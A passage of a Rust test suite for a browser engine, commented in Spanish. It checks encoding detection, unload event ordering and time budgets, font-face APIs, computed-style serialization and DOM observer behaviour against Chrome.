    assert!(t.page.tick(&mut t.host, now + std::time::Duration::from_millis(500)).is_some());
}

/// Documentos en codificaciones heredadas: deteccion sin declaracion, `<meta>`, `characterSet`,
/// URL y texto de las hojas en la codificacion del documento.
#[test]
fn legacy_encoded_documents() {
    use sillar_html::encoding::{Encoding, encode};
    // Con la pista del dominio `.jp` bastan `MIN_CHARS_WITH_HINT` caracteres.
    let text = "日本語のページです。文字コードの判定をためします。ひらがなとカタカナと漢字。".repeat(5);
    let text = text.as_str();
    let mut page = b"<!doctype html><title>t</title><link rel=stylesheet href=s.css><p id=p>".to_vec();
    page.extend_from_slice(&encode(Encoding::ShiftJis, text));
    let mut t = Test::scripted();
    t.resource("https://example.jp/s.css", "text/css", encode(Encoding::ShiftJis, "#p::before { content: '日' }"));
    t.load_as("https://example.jp/p.html", "text/html", &page);
    assert_eq!(t.js("document.characterSet"), "Shift_JIS");
    assert_eq!(t.js("document.getElementById('p').textContent"), text);
    assert_eq!(t.js("const a = document.createElement('a'); a.href = '/x?日'; a.href"), "https://example.jp/x?%93%FA");
    assert_eq!(t.js("document.styleSheets[0].cssRules[0].style.content"), "\"日\"");
    // Con `<meta>`, en otro dominio.
    let mut page = b"<!doctype html><meta charset=euc-kr><p id=p>".to_vec();
    page.extend_from_slice(&encode(Encoding::EucKr, "한국어"));
    let mut t = Test::scripted();
    t.load_as("https://example.test/p.html", "text/html", &page);
    assert_eq!(t.js("document.characterSet"), "EUC-KR");
    assert_eq!(t.js("document.getElementById('p').textContent"), "한국어");
}

/// Un `<meta charset>` tardio no vuelve a analizar el documento si ya corrio algun script: sus
/// efectos no se repiten. Sin scripts ejecutados, si se reinicia con la codificacion nueva.
#[test]
fn late_meta_never_reruns_scripts() {
    let mut body = b"<!DOCTYPE html><script>console.log('una vez'); fetch('/efecto')</script><!--".to_vec();
    body.extend(std::iter::repeat_n(b'x', 3000));
    body.extend_from_slice(b"--><p>\xe1</p><meta charset=iso-8859-5><title>\xd0\xd1</title>");
    let mut t = Test::scripted();
    t.load_as("https://example.test/", "text/html", &body);
    assert_eq!(t.logs(), ["una vez"]);
    assert_eq!(t.host.requests.iter().filter(|r| r.1.url.ends_with("/efecto")).count(), 1);
    assert_eq!(t.js("document.title"), "\u{d0}\u{d1}");
    // El mismo documento sin el script se rehace en ISO-8859-5.
    let mut raw = b"<!DOCTYPE html><!--".to_vec();
    raw.extend(std::iter::repeat_n(b'x', 3000));
    raw.extend_from_slice(b"--><p>\xe1</p><meta charset=iso-8859-5><title>\xd0\xd1</title>");
    let mut t = Test::scripted();
    t.load_as("https://example.test/", "text/html", &raw);
    assert_eq!(t.js("document.title"), "\u{430}\u{431}");
}

/// Los scripts grandes (compilados en otro hilo) sin `charset` en la respuesta usan el atributo
/// `charset` del elemento o la codificacion del documento, igual que los pequenos.
#[test]
fn large_legacy_scripts_use_element_or_document_charset() {
    use sillar_html::encoding::{Encoding, encode};
    let pad = format!("/*{}*/", "x".repeat(6000));
    let mut t = Test::scripted();
    t.resource("https://example.test/a.js", "text/javascript", encode(Encoding::ShiftJis, &format!("{pad}window.a = '日本';")));
    t.resource("https://example.test/b.js", "text/javascript", encode(Encoding::EucKr, &format!("{pad}window.b = '한국';")));
    t.load_as(
        "https://example.test/p.html",
        "text/html",
        b"<!doctype html><meta charset=shift_jis><script src=a.js></script><script src=b.js charset=euc-kr></script>",
    );
    assert_eq!(t.js("a + b"), "日本한국");
}

/// Tampoco se rehace si ya corrio JS que no viene de un `<script>`: un `onerror` de una imagen
/// que falla entre dos trozos de datos se ejecuta una sola vez.
#[test]
fn late_meta_never_reruns_event_handlers() {
    let mut t = Test::scripted();
    let url = "https://example.test/p.html";
    t.host.doc_url = url.into();
    let h = head(url, "text/html");
    t.page.load_document(&mut t.host, &h, t.script.clone());
    let mut first = b"<!DOCTYPE html><img src=/no-existe.png onerror=\"console.log('onerror')\"><!--".to_vec();
    // Mas de lo que espera la deteccion: el analisis avanza con lo recibido.
    first.extend(std::iter::repeat_n(b'x', 20_000));
    first.extend_from_slice(b"-->\xe1");
    t.page.document_data(&mut t.host, &first);
    t.settle();
    assert_eq!(t.logs(), ["onerror"]);
    t.page.document_data(&mut t.host, b"<meta charset=iso-8859-5><title>\xd0\xd1</title>");
    t.page.document_end(&mut t.host, false);
    t.settle();
    assert_eq!(t.logs(), ["onerror"]);
    assert_eq!(t.js("document.title"), "\u{d0}\u{d1}");
}

/// Al rehacer el documento por un `<meta charset>` tardio, sus marcos dejan de existir.
#[test]
fn late_meta_restart_detaches_frames() {
    let mut body = b"<!DOCTYPE html><iframe src=/marco.html></iframe><!--".to_vec();
    body.extend(std::iter::repeat_n(b'x', 20_000));
    body.extend_from_slice(b"--><p>\xe1</p><meta charset=iso-8859-5><title>\xd0\xd1</title>");
    let mut t = Test::new();
    t.load_as("https://example.test/", "text/html", &body);
    assert_eq!(t.host.titles.last().map(String::as_str), Some("\u{430}\u{431}"));
    assert!(!t.host.frame_detached.is_empty(), "el marco del documento descartado sigue vivo");
}

/// El analisis especulativo pide las mismas URL que luego pide el parser: en la codificacion del
/// documento (la precarga no se desperdicia).
#[test]
fn preload_uses_document_encoding() {
    use sillar_html::encoding::{Encoding, encode};
    let mut t = Test::scripted();
    t.resource("https://example.test/i.png?%93%FA", "image/png", png(2, 2, [0, 0, 0, 255]));
    let mut page = b"<!doctype html><meta charset=shift_jis><!--".to_vec();
    // Mas de lo que mira el prescan, para que el analisis empiece sin esperar al final.
    page.extend(std::iter::repeat_n(b'x', 2000));
    page.extend_from_slice(b"--><script src=lento.js></script><img src='i.png?");
    page.extend_from_slice(&encode(Encoding::ShiftJis, "日"));
    page.extend_from_slice(b"'>");
    let url = "https://example.test/p.html";
    t.host.doc_url = url.into();
    let h = head(url, "text/html");
    t.page.load_document(&mut t.host, &h, t.script.clone());
    t.page.document_data(&mut t.host, &page);
    // El script sigue sin llegar: lo que se ha pedido es lo especulativo.
    let asked: Vec<String> = t.host.requests.iter().map(|r| r.1.url.clone()).collect();
    assert!(asked.iter().any(|u| u == "https://example.test/i.png?%93%FA"), "{asked:?}");
    assert!(!asked.iter().any(|u| u.contains("%EF%BF%BD") || u.contains("%E6%97%A5") || u.contains("65533")), "{asked:?}");
}

/// Al retirar el documento: `pagehide` (sin `persisted`), `visibilitychange` y `unload`, en ese
/// orden y sin `beforeunload` (ese lo pide antes el navegador). Un oyente que no termina no
/// retiene la pagina: el plazo es de los tres juntos y despues el documento ya no ejecuta nada.
#[test]
fn unload_fires_in_order_and_cannot_hold_the_page() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>for (const ev of ['beforeunload', 'pagehide', 'unload']) addEventListener(ev, e => console.log(ev + ' ' + e.persisted + ' ' + document.visibilityState)); document.addEventListener('visibilitychange', () => console.log('visibilitychange ' + document.visibilityState));</script>");
    t.page.unload_document(&mut t.host);
    assert_eq!(t.logs(), ["pagehide false visible", "visibilitychange hidden", "unload undefined hidden"]);
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>addEventListener('pagehide', () => { console.log('dentro'); for (;;) {} }); addEventListener('unload', () => console.log('nunca'));</script>");
    t.page.unload_document(&mut t.host);
    assert_eq!(t.logs(), ["dentro"]);
    // Lo corta el plazo de los oyentes de salida, no el de cualquier tarea.
    assert!(t.errors().iter().any(|e| e.starts_with("A script exceeded its time budget (500 ms)")), "{:?}", t.errors());
    t.load("<!DOCTYPE html><script>console.log('siguiente')</script>");
    assert!(t.logs().contains(&"siguiente"), "{:?}", t.logs());
}

/// `beforeunload` que pide el navegador: si piden confirmar, con su plazo propio (despues las
/// tareas vuelven al general), y sin dejar salir lo que intentan entonces (dialogos, ventanas,
/// navegaciones).
#[test]
fn before_unload_for_the_browser() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>addEventListener('beforeunload', e => console.log('b'));</script>");
    assert!(t.page.has_before_unload_listeners());
    assert!(!t.page.before_unload(&mut t.host));
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><p>x");
    assert!(!t.page.has_before_unload_listeners());
    t.js("onbeforeunload = () => 'texto'");
    assert!(t.page.has_before_unload_listeners());
    assert!(t.page.before_unload(&mut t.host));
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>addEventListener('beforeunload', e => { e.preventDefault(); alert('x'); window.open('/otra'); location.href = '/desvio'; });</script>");
    let before = t.urls().len();
    assert!(t.page.before_unload(&mut t.host));
    t.tick(10);
    assert_eq!(t.urls().len(), before, "{:?}", t.urls());
    assert!(t.services.borrow().dialogs.is_empty() && t.host.navigations.is_empty(), "{:?}", t.host.navigations);
    let mut t = Test::scripted();
    // Un plazo general propio, distinto del de salida, para ver que vuelve tras el evento.
    if let Some(o) = &mut t.script {
        o.task_time = std::time::Duration::from_secs(2);
    }
    t.load("<!DOCTYPE html><script>addEventListener('beforeunload', e => { e.preventDefault(); for (;;) {} });</script>");
    assert!(!t.page.before_unload(&mut t.host));
    assert!(t.errors().iter().any(|e| e.starts_with("A script exceeded its time budget (500 ms)")), "{:?}", t.errors());
    // El documento sigue, con el plazo general.
    t.js("console.log('sigue')");
    t.js("setTimeout(() => { for (;;) {} }, 0)");
    t.tick(10);
    assert!(t.logs().contains(&"sigue"));
    assert!(t.errors().iter().any(|e| e.starts_with("A script exceeded its time budget (2000 ms)")), "{:?}", t.errors());
}

/// `document.fonts` es un conjunto (setlike) con las caras `@font-face` del documento, como en
/// Chrome: `size`, `forEach`, iteracion y `has`, con el mismo `FontFace` para la misma regla.
/// Una cara solo con `local()` no dice si cargo (huella digital).
#[test]
fn document_fonts_lists_the_document_font_faces() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>\
         @font-face{font-family:\"Marr Sans\";src:url(nofont.woff2) format(\"woff2\");font-weight:400;font-display:swap}\
         @font-face{font-family:Other Face;src:local(Arial);font-weight:100 900;font-style:italic;unicode-range:U+0000-00FF,U+0131;font-stretch:75% 125%;font-feature-settings:\"liga\" 0}\
         </style><p>x</p><p style='font-family:\"Other Face\"'>y</p>",
    );
    let f = |t: &mut Test, e: &str| t.js(&format!("(F => {{ {e} }})(document.fonts)"));
    assert_eq!(f(&mut t, "return F.size"), "2");
    assert_eq!(
        f(
            &mut t,
            "const a = []; F.forEach((x, y, s) => a.push([x === y, s === F, x.family, x.style, x.weight, x.stretch, x.unicodeRange, x.display, x.featureSettings, String(x)].join('|'))); return a.join(' / ')"
        ),
        "true|true|Marr Sans|normal|400|normal|U+0-10FFFF|swap|normal|[object FontFace] / \
         true|true|Other Face|italic|100 900|75% 125%|U+0-FF, U+131|auto|\"liga\" 0|[object FontFace]"
    );
    assert_eq!(
        f(
            &mut t,
            "const a = [...F]; return [a.length, F.has(a[1]), a[0] === [...F.values()][0], F[Symbol.iterator] === F.values, F.delete(a[0]), F.size, String(F.entries())].join()"
        ),
        "2,true,true,true,false,2,[object FontFaceSet Iterator]"
    );
    assert_eq!(f(&mut t, "try { F.has({}); return 'no' } catch (e) { return e.name }"), "TypeError");
    assert_eq!(f(&mut t, "return [...F][1].status"), "unloaded", "solo local()");
    // Una regla nueva aparece; la que se quita, desaparece.
    t.js("document.head.insertAdjacentHTML('beforeend', '<style id=n>@font-face{font-family:Nueva;src:url(n.woff2)}</style>')");
    assert_eq!(f(&mut t, "return [...F].map(x => x.family).join()"), "Marr Sans,Other Face,Nueva");
    t.js("document.getElementById('n').remove()");
    assert_eq!(f(&mut t, "return F.size"), "2");
}

/// `document.fonts.check()`: `true` si no falta ninguna cara de las que pediria el texto (las del
/// sistema y las familias sin `@font-face` no faltan nunca), `false` si alguna esta sin cargar y
/// `SyntaxError` con un atajo `font` que no vale. Los detectores de fuentes lo llaman.
#[test]
fn document_fonts_check_reports_the_missing_faces() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>\
         @font-face{font-family:W;src:url(w.woff2)}\
         @font-face{font-family:R;src:url(r.woff2);unicode-range:U+41-5A}\
         </style><p>x</p>",
    );
    assert_eq!(
        t.js("const F = document.fonts; [F.check('16px Arial'), F.check('1px serif'), F.check('bold italic 12px/2 system-ui', 'hola'), F.check('16px NoExiste')].join()"),
        "true,true,true,true"
    );
    assert_eq!(
        t.js("[F.check('16px W'), F.check('16px \"W\", serif'), F.check('16px R', 'abc'), F.check('16px R', 'ABC'), F.check('16px R')].join()"),
        "false,false,true,false,true"
    );
    for bad in ["'Arial'", "''", "'inherit'", "'16px var(--x)'", "'16px A; color: red'"] {
        assert_eq!(t.js(&format!("try {{ F.check({bad}); 'no' }} catch (e) {{ e.name }}")), "SyntaxError", "{bad}");
    }
}

/// `clientWidth`, `clientHeight`, `scrollWidth` y `scrollHeight` son pixeles enteros, y al final
/// del desplazamiento `scrollTop + clientHeight` es justo `scrollHeight`: las listas sin fin lo
/// comparan.
#[test]
fn client_and_scroll_sizes_are_whole_pixels() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>body{margin:0}div{width:100.6px;height:100.6px;overflow:hidden}p{margin:0;width:300.4px;height:300.4px}\
         #b{width:100.3px;height:100.3px;overflow:visible}</style><div id=a><p></p></div><div id=b></div>",
    );
    assert_eq!(t.js("const m = e => [e.clientWidth, e.clientHeight, e.scrollWidth, e.scrollHeight].join(' '); m(a)"), "101 101 300 300");
    assert_eq!(t.js("m(b)"), "100 100 100 100");
    assert_eq!(t.js("a.scrollTop = a.scrollLeft = 1e6; [a.scrollTop, a.scrollLeft, a.scrollTop + a.clientHeight - a.scrollHeight].join(' ')"), "199 199 0");
}

/// Lo que `getComputedStyle` resuelve como Chrome: el tamano de los elementos reemplazados en
/// linea, los origenes de las transformaciones en pixeles, el color del cursor de texto, el
/// espacio entre palabras, el ancho del contorno sin estilo y las `url()` absolutas.
#[test]
fn computed_style_resolves_used_values_like_chrome() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>body{margin:0}#d{height:40px;width:300px;color:red}</style><div id=d></div>\
         <canvas id=c></canvas><video id=f></video><span id=s>x</span><p id=n style='display:none'></p>\
         <div id=u style=\"background-image:url(a.png), url(#m);cursor:url(c.cur), auto;outline-width:7px\">x</div>",
    );
    t.js("const g = (e, ...p) => p.map(x => getComputedStyle(e).getPropertyValue(x)).join(' | ')");
    assert_eq!(t.js("g(c, 'width', 'height', 'transform-origin')"), "300px | 150px | 150px 75px");
    assert_eq!(t.js("g(f, 'width', 'height')"), "300px | 150px");
    assert_eq!(t.js("g(s, 'width', 'transform-origin', 'perspective-origin')"), "auto | 0px 0px | 0px 0px");
    assert_eq!(t.js("g(d, 'transform-origin', 'perspective-origin', 'caret-color')"), "150px 20px | 150px 20px | rgb(255, 0, 0)");
    assert_eq!(t.js("g(n, 'transform-origin')"), "50% 50%");
    assert_eq!(t.js("g(d, 'word-spacing', 'letter-spacing', 'outline-style', 'outline-width', 'column-rule-width')"), "0px | normal | none | 3px | 3px");
    assert_eq!(t.js("g(u, 'outline-width')"), "7px");
    assert_eq!(t.js("getComputedStyle(u).backgroundImage === `url(\"${new URL('a.png', document.baseURI)}\"), url(\"#m\")`"), "true");
    assert_eq!(t.js("getComputedStyle(u).cursor === `url(\"${new URL('c.cur', document.baseURI)}\"), auto`"), "true");
}

/// Un `<img>` recien creado por marcado o clonado aun no esta `complete`, y su `decode()` espera a
/// que cargue, como en Chrome: los cargadores diferidos lo llaman nada mas insertarlo.
#[test]
fn images_created_from_markup_wait_to_decode() {
    let mut t = Test::scripted();
    t.resource("https://example.test/dir/i.png", "image/png", common::png(40, 20, [255, 0, 0, 255]));
    t.load("<!DOCTYPE html><img id=p src=i.png><script>window.parsed = p.complete</script><div id=d></div><template id=tp><img src='i.png?c'></template>");
    assert_eq!(t.js("[parsed, p.complete, p.naturalWidth].join()"), "false,true,40");
    t.js("const log = []; const watch = (k, i) => { log.push(k + ' ' + i.complete + ' ' + i.naturalWidth); i.decode().then(() => log.push(k + ' decoded ' + i.naturalWidth), e => log.push(k + ' ' + e.name)); };\
          d.innerHTML = '<img src=\"i.png?i\">'; watch('inner', d.firstChild);\
          d.insertAdjacentHTML('beforeend', '<img src=\"i.png?a\">'); watch('adjacent', d.lastChild);\
          d.append(document.importNode(tp.content, true)); watch('template', d.lastElementChild);\
          const e = document.createElement('div'); e.innerHTML = '<img src=\"\">'; d.append(e); log.push('empty ' + e.firstChild.complete);");
    assert_eq!(t.js("log.join()"), "inner false 0,adjacent false 0,template false 0,empty true");
    t.resource("https://example.test/dir/i.png?i", "image/png", common::png(40, 20, [255, 0, 0, 255]));
    t.resource("https://example.test/dir/i.png?a", "image/png", common::png(40, 20, [255, 0, 0, 255]));
    t.resource("https://example.test/dir/i.png?c", "image/png", common::png(40, 20, [255, 0, 0, 255]));
    t.settle();
    assert_eq!(t.js("log.slice(4).sort().join()"), "adjacent decoded 40,inner decoded 40,template decoded 40");
}

/// `matchMedia` y `mediaText` escriben las consultas como Chrome y Firefox, y
/// `(-webkit-transform-3d)` es cierta.
#[test]
fn media_queries_serialize_like_chrome() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>@media  SCREEN and (Min-Width:1PX){p{color:red}}</style><p>x</p>");
    for (written, media) in [
        ("(min-width:1px)", "(min-width: 1px)"),
        ("  SCREEN  AND (Min-Width : 1PX)  ", "screen and (min-width: 1px)"),
        ("screen,, print", "screen, not all, print"),
        ("all and (color)", "(color)"),
        ("only all and (color)", "only all and (color)"),
        ("(aspect-ratio:16/10)", "(aspect-ratio: 16 / 10)"),
        ("(aspect-ratio:2)", "(aspect-ratio: 2 / 1)"),
        ("(600px<=width<=900px)", "(600px <= width <= 900px)"),
        ("((color) and (hover)) or (pointer:fine)", "((color) and (hover)) or (pointer: fine)"),
        ("(orientation:PORTRAIT)", "(orientation: portrait)"),
        ("(max-width: 100.50px)", "(max-width: 100.5px)"),
        ("screen and (-ms-high-contrast:none)", "screen and (-ms-high-contrast:none)"),
        ("screen and", "not all"),
        ("", ""),
    ] {
        assert_eq!(t.js(&format!("matchMedia('{written}').media")), media, "{written:?}");
    }
    assert_eq!(t.js("['(-webkit-transform-3d)', '(transform-3d)', '(-webkit-transform-3d:1)'].map(q => matchMedia(q).matches).join()"), "true,false,true");
    assert_eq!(
        t.js("const r = document.styleSheets[0].cssRules[0]; [r.media.mediaText, r.conditionText, r.cssText.split('{')[0].trim()].join('|')"),
        "screen and (min-width: 1px)|screen and (min-width: 1px)|@media screen and (min-width: 1px)"
    );
}

/// Un rango vacio dentro de un texto mide donde estaria el cursor (un rectangulo sin ancho); en
/// un limite entre elementos o en texto sin caja, nada.
#[test]
fn collapsed_ranges_in_text_have_a_caret_rect() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>body{margin:0}div{font:16px/20px monospace}</style><div id=d>abcd</div><div id=h style='display:none'>zz</div>");
    t.js("const at = (n, i) => { const r = document.createRange(); r.setStart(n, i); r.collapse(true); return r; };\
          const whole = document.createRange(); whole.selectNodeContents(d); const w = whole.getBoundingClientRect();");
    assert_eq!(
        t.js("[0, 2, 4].map(i => { const r = at(d.firstChild, i), b = r.getBoundingClientRect(); return [r.getClientRects().length, b.width, Math.round(b.x / (w.width / 4)), b.height === w.height, b.y === w.y].join(' ') }).join()"),
        "1 0 0 true true,1 0 2 true true,1 0 4 true true"
    );
    assert_eq!(
        t.js("[at(d, 0), at(d, 1), at(h.firstChild, 1)].map(r => r.getClientRects().length + ' ' + r.getBoundingClientRect().height).join()"),
        "0 0,0 0,0 0"
    );
}

/// Las formas cortas de Chrome al leer un estilo declarado y el computado: sombras, transiciones,
/// animaciones, degradados, `inset()` y el eje de `rotate`.
#[test]
fn style_values_serialize_like_chrome() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><div id=d style='color:rgb(0, 128, 0)'>x</div>");
    t.js("const both = (p, v) => { d.style.setProperty(p, v); const out = d.style.getPropertyValue(p) + ' / ' + getComputedStyle(d).getPropertyValue(p); d.style.removeProperty(p); return out; }");
    for (property, value, specified, computed) in [
        ("box-shadow", "1px 1px red", "red 1px 1px", "rgb(255, 0, 0) 1px 1px 0px 0px"),
        ("box-shadow", "inset 0 0 0 1px", "0px 0px 0px 1px inset", "rgb(0, 128, 0) 0px 0px 0px 1px inset"),
        ("text-shadow", "1px 1px", "1px 1px", "rgb(0, 128, 0) 1px 1px 0px"),
        ("transition", "all 0.3s ease 0s", "0.3s", "0.3s"),
        ("transition", "opacity .3s ease-in 1s", "opacity 0.3s ease-in 1s", "opacity 0.3s ease-in 1s"),
        ("transition", "none", "none", "none"),
        ("animation", "x 1s linear infinite", "1s linear infinite x", "1s linear infinite x"),
        ("animation", "none", "none", "none"),
        ("clip-path", "inset(1px round 2px)", "inset(1px round 2px)", "inset(1px round 2px)"),
        ("rotate", "x 90deg", "x 90deg", "x 90deg"),
    ] {
        assert_eq!(t.js(&format!("both('{property}', '{value}')")), format!("{specified} / {computed}"), "{property}: {value}");
    }
    assert_eq!(t.js("d.style.backgroundImage = 'linear-gradient(to right, red, blue)'; d.style.backgroundImage"), "linear-gradient(to right, red, blue)");
    assert_eq!(t.js("d.style.backgroundImage = 'linear-gradient(to top left, red, blue)'; d.style.backgroundImage"), "linear-gradient(to left top, red, blue)");
}

/// `checkVisibility` con sus opciones, el `offsetParent` de lo fijo dentro de algo transformado y
/// el `contentRect` de `ResizeObserver`, como en Chrome y Firefox.
#[test]
fn visibility_offset_parent_and_resize_rects() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><style>body{margin:0}</style><div id=a style='opacity:0'><i id=a1>x</i></div><div id=b style='visibility:hidden'>x</div>\
         <div id=c style='content-visibility:hidden'><i id=c1>x</i></div><div id=d style='display:contents'>x</div><div id=e style='display:none'>x</div>\
         <div id=t style='transform:scale(1)'><div id=ft style='position:fixed;top:3px'>q</div></div><p id=fx style='position:fixed'>q</p>\
         <div id=ro style='padding:3px 0 0 7px;width:40px;height:10px'></div><span id=ri>inline text</span>",
    );
    assert_eq!(
        t.js("[a, a1, b, c, c1, d, e].map(x => [x.checkVisibility(), x.checkVisibility({opacityProperty: true}), x.checkVisibility({checkVisibilityCSS: true})].map(Number).join('')).join()"),
        "101,101,110,111,000,000,000"
    );
    assert_eq!(t.js("[ft.offsetParent.id, ft.offsetTop, fx.offsetParent].join()"), "t,3,");
    t.js("window.seen = []; const o = new ResizeObserver(es => es.forEach(e => { const r = e.contentRect; seen.push([e.target.id, r.x, r.y, r.width, r.height].join(' ')) })); o.observe(ro); o.observe(ri)");
    t.settle();
    t.tick(50);
    assert_eq!(t.js("seen.join()"), "ro 7 3 40 10,ri 0 0 0 0");
}

/// Cada nodo de texto que se anade a un `<style>` (o se quita) cambia su hoja, como en Chrome:
/// Aphrodite (Khan Academy) mete asi sus reglas y sin esto solo valian las primeras. Un `<script>`
/// vacio se ejecuta al recibir su texto, una sola vez.
#[test]
fn text_children_update_style_and_script_contents() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><p id=p class=c>x</p>");
    assert_eq!(
        t.js("var s = document.createElement('style'); document.head.append(s); s.append(document.createTextNode('.a{color:red}')); var n = [s.sheet.cssRules.length]; s.append(document.createTextNode('.c{color:rgb(0, 0, 255)}')); n.push(s.sheet.cssRules.length, getComputedStyle(p).color); n.join()"),
        "1,2,rgb(0, 0, 255)"
    );
    assert_eq!(t.js("s.lastChild.remove(); [s.sheet.cssRules.length, getComputedStyle(p).color].join()"), "1,rgb(0, 0, 0)");
    assert_eq!(
        t.js("window.runs = 0; var k = document.createElement('script'); document.body.append(k); k.append(document.createTextNode('runs++')); k.append(document.createTextNode(';runs++')); runs"),
        "1"
    );
}

/// Anadir reglas a un `<style>` nodo a nodo no vuelve a leer la hoja en cada uno (era cuadratico):
/// se lee cuando hace falta.
#[test]
fn style_text_nodes_are_read_once_when_needed() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><p id=p class=c999>x</p>");
    let before = t.page.style_installs();
    assert_eq!(
        t.js("var s = document.createElement('style'); document.head.append(s); for (let i = 0; i < 2000; i++) s.append(document.createTextNode('.c' + i + '{color:rgb(0, 0, ' + (i % 256) + ')}')); [s.sheet.cssRules.length, getComputedStyle(p).color].join()"),
        "2000,rgb(0, 0, 231)"
    );
    let n = t.page.style_installs() - before;
    assert!(n <= 3, "{n} lecturas de la hoja");
}

/// Un `<script>` vacio que puso el parser tambien se ejecuta al recibir texto por el DOM, como en
/// Chrome.
#[test]
fn empty_parser_script_runs_when_it_gets_text() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script id=k></script><p>x</p>");
    assert_eq!(t.js("window.runs = 0; k.append(document.createTextNode('runs++')); k.append(document.createTextNode(';runs++')); runs"), "1");
}

/// Las caras de letra no dejan ver direcciones de memoria: aunque la pagina cambie `Map`,
/// `WeakMap` y `Array.prototype.map`, la cola de `FontFace` no le pasa nada que lo parezca.
#[test]
fn font_faces_never_show_addresses() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><style>@font-face{font-family:A;src:local(Arial)}</style><p>x</p>");
    let seen = t.js(
        "const seen = [], push = [].push, apply = Reflect.apply; const spy = (P, k) => { const o = P[k]; P[k] = function (...a) { apply(push, seen, a); return apply(o, this, a); }; };\
         spy(Map.prototype, 'set'); spy(Map.prototype, 'get'); spy(WeakMap.prototype, 'set'); spy(WeakMap.prototype, 'get'); spy(Array.prototype, 'map');\
         spy(Array.prototype, 'includes'); spy(Promise.prototype, 'then');\
         const f = new FontFace('B', 'url(b.woff2)'); document.fonts.add(f); f.status; f.load();\
         [...document.fonts].forEach(x => x.status); document.fonts.has(f); document.fonts.delete(f);\
         const nums = []; const walk = v => { if (typeof v === 'number') apply(push, nums, [v]); else if (Array.isArray(v)) for (const x of v) walk(x); };\
         for (const v of seen) walk(v); [seen.length, nums.filter(n => n > 1e6).length, document.fonts.size].join()",
    );
    let parts: Vec<&str> = seen.split(',').collect();
    assert_eq!(parts.get(1), Some(&"0"), "{seen}");
    assert_eq!(parts.get(2), Some(&"1"), "{seen}");
}

/// `console.error(e)` muestra la traza del error, tambien de una `DOMException`, con la fuente y
/// la linea de quien llama, como Chrome: sin ella no se sabe de donde viene un `TypeError`.
#[test]
fn console_shows_error_stacks_and_where_it_was_called() {
    let mut t = Test::scripted();
    t.load(
        "<!DOCTYPE html><script>\nfunction f(o) { return o.x.y }\ntry { f({}) } catch (e) { console.error(e) }\n\
         try { document.querySelector('##') } catch (e) { console.error('fallo:', e) }\n</script>",
    );
    let e = t.errors();
    assert!(e[0].starts_with("TypeError: Cannot read properties of undefined") && e[0].contains("\n    at f (https://example.test/dir/page.html:2:"), "{e:?}");
    assert!(e[1].starts_with("fallo: SyntaxError: ") && e[1].contains("\n    at "), "{e:?}");
    let at = &t.host.console_at;
    assert_eq!(at[at.len() - 2..], [("https://example.test/dir/page.html".to_string(), 3), ("https://example.test/dir/page.html".to_string(), 4)]);
}

#[test]
fn reparto_del_heap_en_pruebas() {
    let mut t = Test::scripted();
    t.load("<!DOCTYPE html><script>var basura = []; for (var i = 0; i < 3000; i++) basura.push({ a: i }); var vivos = []; for (var i = 0; i < 2000; i++) vivos.push({ a: i, b: i });</script>");
    let n =
        |s: &str| -> usize { s.lines().find_map(|l| l.trim().strip_prefix("objetos <=2 props: ")).and_then(|r| r.split(' ').next()).unwrap().parse().unwrap() };
    let a = t.js("%heap");
    assert!(a.starts_with("heap JS: "), "{a}");
    // Tras una recoleccion completa: lo que se suelta deja de contar.
    t.js("basura = null; 0");
    let b = t.js("%heap");
    assert!(n(&a) >= n(&b) + 3000 && n(&b) >= 2000, "{a}\n{b}");
    t.js("vivos = null; 0");
    assert!(n(&t.js("%heap")) + 2000 <= n(&b));
    // Solo la orden de pruebas lo ve: para la pagina no es JS, como en Chrome.
    t.load("<!DOCTYPE html><script>var r = []; for (const f of [() => eval('%heap'), () => Function('%heap'), () => (0, eval)('%heap')]) { try { f(); r.push('no') } catch (e) { r.push(e.name) } } console.log(r.join())</script><script>%heap</script>");
    assert_eq!(t.logs().last().copied(), Some("SyntaxError,SyntaxError,SyntaxError"));
    assert!(t.errors().iter().any(|e| e.contains("SyntaxError")), "{:?}", t.errors());
}

#[test]
fn parser_insertions_reach_mutation_observers() {
    // Como el cargador de Facebook (WhatsApp Web): observa <html> con subtree y engancha `load`
    // a cada <script data-h> que inserta el parser; los registros salen antes de esos `load`.
    let mut t = Test::scripted();
    for n in ["a", "b", "c"] {
        t.resource(&format!("https://example.test/dir/{n}.js"), "text/javascript", format!("console.log('ejecutado {n}')"));
    }
    t.load(
        "<!DOCTYPE html><html><head><script>
           new MutationObserver(ms => { for (const m of ms) for (const n of m.addedNodes) {
             if (n.nodeName === 'SCRIPT' && n.dataset.h) { console.log('observado ' + n.dataset.h + ' en ' + m.target.nodeName); n.addEventListener('load', () => console.log('load ' + n.dataset.h)); }
             else if (n.nodeType === 3 && n.data.trim()) console.log('texto ' + n.data.trim() + ' tras ' + (m.previousSibling && m.previousSibling.nodeName));
             else if (n.nodeType === 8) console.log('comentario ' + n.data);
             else if (n.nodeName === 'TEMPLATE') console.log('template ' + n.content.childNodes.length);
           } }).observe(document.documentElement, { childList: true, subtree: true });
         </script>
         <script src=a.js data-h=A async></script><script src=b.js data-h=B></script></head>
         <body><p>hola</p><!--c--><template><i>dentro</i></template><script src=c.js data-h=C async></script></body></html>",
    );
    let logs = t.logs();
    for (a, b) in
        [("observado A en HEAD", "load A"), ("observado B en HEAD", "load B"), ("observado C en BODY", "load C"), ("observado B en HEAD", "ejecutado b")]
    {
        let (i, j) = (logs.iter().position(|l| *l == a), logs.iter().position(|l| *l == b));
        assert!(i.is_some() && j.is_some() && i < j, "{a} antes de {b}: {logs:?}");
    }
